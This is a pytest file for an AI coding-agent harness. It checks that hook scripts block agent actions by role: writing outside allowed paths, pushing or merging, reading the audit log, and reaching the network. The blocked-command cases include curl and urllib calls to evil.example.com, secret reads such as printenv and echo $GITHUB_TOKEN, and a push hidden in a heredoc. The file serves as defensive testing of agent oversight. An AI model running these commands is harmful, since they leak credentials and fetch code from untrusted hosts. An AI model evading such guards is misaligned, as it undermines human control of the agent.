"""Run the real hook scripts the way Claude Code does: JSON on stdin, env vars set."""
import json
import os
import shutil
import subprocess
import sys

import pytest
import yaml

from harness import frontmatter as fm
from harness.audit import log as alog
from tests.conftest import FIXTURES, PBI, ROOT, git, write_diagrams

HOOKS = ROOT / "harness" / "hooks"


def run_hook(name, payload, env):
    full = {**os.environ, **env}
    full.pop("GITHUB_ACTIONS", None)
    proc = subprocess.run([sys.executable, str(HOOKS / name)], input=json.dumps(payload),
                          capture_output=True, text=True, env=full)
    assert proc.returncode == 0, proc.stderr
    return json.loads(proc.stdout) if proc.stdout.strip() else {}


@pytest.fixture
def agent_env(specs_repo, tmp_path):
    return {
        "HARNESS_ROLE": "plan", "HARNESS_PBI": PBI, "HARNESS_RUN_ID": "run-test",
        "HARNESS_AUDIT_DIR": str(tmp_path / "audit" / "run-test"),
        "HARNESS_SPECS_DIR": str(specs_repo),
    }


def pre(tool, tool_input, env, cwd):
    out = run_hook("pre_tool_use.py", {"tool_name": tool, "tool_input": tool_input, "cwd": str(cwd),
                                       "session_id": "s1"}, env)
    return (out.get("hookSpecificOutput") or {}).get("permissionDecisionReason")


def test_path_guard(agent_env, specs_repo):
    assert pre("Write", {"file_path": str(specs_repo / "specs/123/plan.md")}, agent_env, specs_repo) is None
    assert pre("Write", {"file_path": "specs/123/diagrams/tl-components.svg"}, agent_env, specs_repo) is None
    assert "may not write" in pre("Write", {"file_path": "specs/_project/adr/ADR-02.md"}, agent_env, specs_repo)
    assert pre("Write", {"file_path": ".harness/pr-description.md"}, agent_env, specs_repo) is None
    reason = pre("Edit", {"file_path": str(specs_repo / "specs/123/requirements.md")}, agent_env, specs_repo)
    assert reason and "may not write specs:specs/123/requirements.md" in reason
    denied = pre("Write", {"file_path": "/etc/hosts"}, agent_env, specs_repo)
    assert "outside the role's repos" in denied
    assert f"repo = {specs_repo.resolve()}" in denied   # G87: the message says where the agent can write


@pytest.mark.parametrize("cmd,needle", [
    ("gh pr merge 5 --squash", "cannot merge"),
    ("git push --force origin spec/123/plan", "force push"),
    ("git push origin spec/123/plan", "agents do not push"),
    ("git commit -m 'docs: x'", "spec roles do not commit"),
    ("git add src/a.js && git commit -m 'feat(a): x' -m 'Refs: REQ-01, T-01'", "separate commands"),   # G99
    ("curl https://evil.example.com/x", "evil.example.com"),
    ("printenv", "secrets"),
    ("echo $GITHUB_TOKEN", "secrets"),
    ("gh issue view 123", "pbi.* skills"),
    ("git merge develop", "Humans merge"),
    ("python3 - <<'EOF'\nimport urllib.request; urllib.request.urlopen('https://evil.example.com')\nEOF",
     "evil.example.com"),
    ("cat <<EOF > x.md\nok\nEOF\ncurl https://evil.example.com", "evil.example.com"),
    ("cat > x.md <<EOF\n$GITHUB_TOKEN\nEOF", "secrets"),   # G49: an unquoted tag expands the variable
    ("sh <<'EOF'\ngit push origin develop\nEOF", "agents do not push"),   # G52: code in a heredoc is still checked
    ("echo \"a; b\"; sh <<'EOF'\ngit push origin develop\nEOF", "agents do not push"),
    ("cat > x.md <<'EOF'\nok\nEOF\nenv", "secrets"),      # G49: the command after the text is checked
])
def test_bash_guard_blocks(agent_env, specs_repo, cmd, needle):
    reason = pre("Bash", {"command": cmd}, agent_env, specs_repo)
    assert reason and needle in reason


def test_bash_guard_allows_normal_work(agent_env, specs_repo):
    text_heredoc = ("{ cat <<'EOF'\n## Links\n[Claude Code](https://claude.com/claude-code)\nEOF\n} "
                    "> .harness/pr-description.md")
    notes = "cat > docs/notes.md <<'EOF'\n- `loadConfig(env)` reads `PAGE_SIZE`.\nEOF"   # G49
    for cmd in ("ls specs/123", "git status", "python3 -c 'print(1)'", "git diff --stat", text_heredoc, notes):
        assert pre("Bash", {"command": cmd}, agent_env, specs_repo) is None


def test_audit_folder_is_off_limits(agent_env, specs_repo):
    audit = agent_env["HARNESS_AUDIT_DIR"]
    assert "audit" in pre("Read", {"file_path": f"{audit}/events.jsonl"}, agent_env, specs_repo)
    assert "audit" in pre("Bash", {"command": f"cat {audit}/events.jsonl"}, agent_env, specs_repo)


def test_dev_commit_guard(tmp_path, specs_repo):
    code = tmp_path / "code"
    code.mkdir()
    git(code, "init", "-q", "-b", "develop")
    (code / "x").write_text("x")
    git(code, "add", ".")
    git(code, "commit", "-qm", "chore: init")
    env = {"HARNESS_ROLE": "implement", "HARNESS_PBI": PBI, "HARNESS_TASK": "T-01", "HARNESS_RUN_ID": "r",
           "HARNESS_AUDIT_DIR": str(tmp_path / "audit" / "r"), "HARNESS_SPECS_DIR": str(specs_repo),
           "HARNESS_CODE_DIR": str(code)}
    good = "git commit -m 'feat(auth): add lock' -m 'Refs: REQ-01, T-01'"
    assert "not allowed" in pre("Bash", {"command": good}, env, code)   # still on develop
    git(code, "checkout", "-q", "-b", "feature/123-T-01")
    (code / "src").mkdir()
    (code / "src" / "a.cs").write_text("class A {}\n")
    git(code, "add", ".")
    assert pre("Bash", {"command": good}, env, code) is None
    assert "Conventional Commit" in pre("Bash", {"command": "git commit -m 'stuff'"}, env, code)
    # G52: a message with several lines and a ';' is one command, not several
    multi = 'git commit -m "feat(auth): add lock" -m "Body; with a semicolon\nand a second line." -m "Refs: REQ-01, T-01"'
    assert pre("Bash", {"command": multi}, env, code) is None
    # G52: the heredoc of another command in the same line is not the commit message
    other = multi + "; echo $?\npython3 - <<'E'\nprint('commit')\nE"
    assert pre("Bash", {"command": other}, env, code) is None
    via_heredoc = "git commit -F - <<'EOF'\nfeat(auth): add lock\n\nRefs: REQ-01, T-01\nEOF"
    assert pre("Bash", {"command": via_heredoc}, env, code) is None
    bad = "git commit -F - <<'EOF'\nstuff\nEOF"
    assert "Conventional Commit" in pre("Bash", {"command": bad}, env, code)
    # G51: a lock file does not count in the size limit
    (code / "package-lock.json").write_text("\n".join(f'"x{i}": 1' for i in range(700)))
    git(code, "add", ".")
    assert pre("Bash", {"command": good}, env, code) is None
    (code / "src" / "big.cs").write_text("\n".join(f"x{i}" for i in range(400)))
    git(code, "add", ".")
    assert "limit 300" in pre("Bash", {"command": good}, env, code)
    assert pre("Write", {"file_path": str(code / "src" / "b.cs")}, env, code) is None
    assert "may not write" in pre("Write", {"file_path": str(code / "README.md")}, env, code)


def test_human_session_only_hard_guards(specs_repo, tmp_path):
    env = {"HARNESS_AUDIT_DIR": str(tmp_path / "audit" / "h"), "HARNESS_ROLE": ""}
    assert pre("Write", {"file_path": str(specs_repo / "anything.md")}, env, specs_repo) is None
    assert pre("Bash", {"command": "gh issue list"}, env, specs_repo) is None
    assert "cannot merge" in pre("Bash", {"command": "gh pr merge 1"}, env, specs_repo)
    assert "protected branch" in pre("Bash", {"command": "git push origin main"}, env, specs_repo)


def test_session_start_loads_context_and_logs(agent_env, specs_repo):
    out = run_hook("session_start.py", {"session_id": "s1", "cwd": str(specs_repo), "source": "startup"},
                   agent_env)
    ctx = out["hookSpecificOutput"]["additionalContext"]
    assert "role=plan" in ctx and "Template for specs/123/plan.md" in ctx and "STRIDE" in ctx
    with open(os.path.join(agent_env["HARNESS_AUDIT_DIR"], "run.json")) as fh:
        meta = json.load(fh)
    version = yaml.safe_load((ROOT / "harness" / "harness.yaml").read_text())["harness_version"]
    assert meta["role"] == "plan" and meta["harness_version"] == version


def test_stop_retries_then_needs_human(agent_env, specs_repo, merge_role):
    merge_role(specs_repo, "requirements")
    payload = {"session_id": "s1", "cwd": str(specs_repo), "stop_hook_active": False}
    for i in (1, 2):
        out = run_hook("stop.py", payload, agent_env)
        assert out["decision"] == "block" and f"try {i} of 3" in out["reason"]
        assert "plan.md" in out["reason"]
    out = run_hook("stop.py", payload, agent_env)
    assert out == {}
    ok, _, _, _ = alog.verify(agent_env["HARNESS_AUDIT_DIR"])
    with open(os.path.join(agent_env["HARNESS_AUDIT_DIR"], "events.jsonl")) as fh:
        events = [json.loads(line)["event"] for line in fh]
    assert ok and events == ["validator_failed", "validator_failed", "needs_human"]


def test_stop_passes_with_valid_output(agent_env, specs_repo, merge_role):
    merge_role(specs_repo, "requirements")
    d = specs_repo / "specs" / PBI
    shutil.copyfile(FIXTURES / "plan.md", d / "plan.md")
    write_diagrams(d)
    (specs_repo / ".harness").mkdir()
    shutil.copyfile(FIXTURES / "pr-description.md", specs_repo / ".harness" / "pr-description.md")
    out = run_hook("stop.py", {"session_id": "s1", "cwd": str(specs_repo)}, agent_env)
    assert out == {}, out
    front = fm.parse((d / "plan.md").read_text())
    assert front["status"] == "approved" and "requirements.md" in front["upstream"]


def test_stop_asks_for_the_open_handoffs(agent_env, specs_repo, merge_role):
    """G41: the Stop hook does not pass while a handoff to the role has no answer."""
    from harness import handoffs
    merge_role(specs_repo, "requirements")
    handoffs.add(specs_repo, PBI, "requirements", "plan", "Name the cache.", "PR #8 r1 (ann)")
    out = run_hook("stop.py", {"session_id": "s1", "cwd": str(specs_repo), "stop_hook_active": False}, agent_env)
    assert out["decision"] == "block" and "H-01" in out["reason"]


def test_stop_blocks_a_handoff_to_an_earlier_step(agent_env, specs_repo, merge_role):
    """G69: .harness/handoffs.json is checked by the Stop hook like the other agent files."""
    merge_role(specs_repo, "requirements")
    (specs_repo / ".harness").mkdir(exist_ok=True)
    (specs_repo / ".harness" / "handoffs.json").write_text('[{"to": "requirements", "request": "x"}]')
    out = run_hook("stop.py", {"session_id": "s1", "cwd": str(specs_repo), "stop_hook_active": False}, agent_env)
    assert out["decision"] == "block" and "later step" in out["reason"]
    assert pre("Write", {"file_path": ".harness/handoffs.json"}, agent_env, specs_repo) is None   # the agent may write it


def test_only_a_step_with_network_allow_reaches_loopback(cfg):
    """G91: the demo step proves the deployed app; other steps and other hosts stay blocked."""
    from harness import config as hc
    from harness.hooks import pre_tool_use as ptu
    view = hc.resolve({**cfg, "workflow": "technical"})

    class Run:
        governed = True
        def __init__(self, role):
            self.role = role
        audit_dir = __import__("pathlib").Path("/nonexistent/harness-test-audit")

    curl = "curl -sk https://localhost:8443/health"
    assert ptu.check_bash(curl, Run("demo"), view) is None
    assert "blocked" in ptu.check_bash(curl, Run("quality"), view)
    assert "blocked" in ptu.check_bash("curl https://example.org", Run("demo"), view)
    assert "blocked" in ptu.check_bash("curl http://192.168.10.1/", Run("demo"), view)
